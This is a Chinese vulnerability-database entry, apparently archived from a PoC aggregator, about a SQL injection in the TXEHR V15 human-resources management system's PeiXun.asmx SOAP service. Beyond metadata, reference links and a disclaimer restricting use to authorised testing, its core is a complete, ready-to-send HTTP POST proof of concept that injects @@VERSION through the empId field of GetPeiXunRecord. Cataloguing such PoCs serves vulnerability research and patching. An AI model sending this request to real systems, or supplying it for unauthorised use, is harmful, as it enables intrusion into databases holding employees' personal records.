---
title: 同享人力资源管理系统 TXEHR V15 PeiXun.asmx SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 同享人力资源管理系统
published: '2025-10-22'
poc: Public
language: http
source: https://vip.vulbox.com/detail/1980875675036422144
biupoc_url: https://poc.biu.life/ti/rE9l1lifeEk9A-eetKTl2mW3mEaP1u8i6_pVAeDskvnzwhMfKOaqZcmh9o_r2q7L0qQcUcRameuxW2JIVIo7MhxTeeZykQnB6skgGmN11ABPRWkaP5kWS0O_kUecmdY
references:
- https://cn-sec.com/archives/5220454.html
- https://www.gm7.org/archives/97699
- https://ddpoc.com/DVB-2026-11178.html
- https://blog.csdn.net/weixin_45790890/article/details/141137476
- https://cn-sec.com/archives/tag/v15
---

# 同享人力资源管理系统 TXEHR V15 PeiXun.asmx SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/rE9l1lifeEk9A-eetKTl2mW3mEaP1u8i6_pVAeDskvnzwhMfKOaqZcmh9o_r2q7L0qQcUcRameuxW2JIVIo7MhxTeeZykQnB6skgGmN11ABPRWkaP5kWS0O_kUecmdY) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：同享人力资源管理系统
- **收录日期**：2025-10-22
- **PoC 状态**：Public

## 描述

同享人力资源管理系统 TXEHR V15 PeiXun.asmx SQL注入漏洞

## PoC

```http
POST /MobileService/PeiXun.asmx HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.7103.48 Safari/537.36
Accept-Encoding: gzip, deflate
Accept: */*
Connection: keep-alive
Content-Type: text/xml; charset=utf-8
SOAPAction: "http://tempuri.org/GetPeiXunRecord"
Content-Length: 409

<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
 <soap:Body>
 <GetPeiXunRecord xmlns="http://tempuri.org/">
 <company></company>
 <empId>@@VERSION</empId>
 <pageIndex>1</pageIndex>
 <size>10</size>
 </GetPeiXunRecord>
 </soap:Body>
</soap:Envelope>
```

独立文件：[`pocs/2025/2025_同享人力资源管理系统-txehr-v15-peixun-asmx-sql注入漏洞.http`](../../pocs/2025/2025_同享人力资源管理系统-txehr-v15-peixun-asmx-sql注入漏洞.http)


## 参考链接

- 来源：https://vip.vulbox.com/detail/1980875675036422144
- https://cn-sec.com/archives/5220454.html
- https://www.gm7.org/archives/97699
- https://ddpoc.com/DVB-2026-11178.html
- https://blog.csdn.net/weixin_45790890/article/details/141137476
- https://cn-sec.com/archives/tag/v15
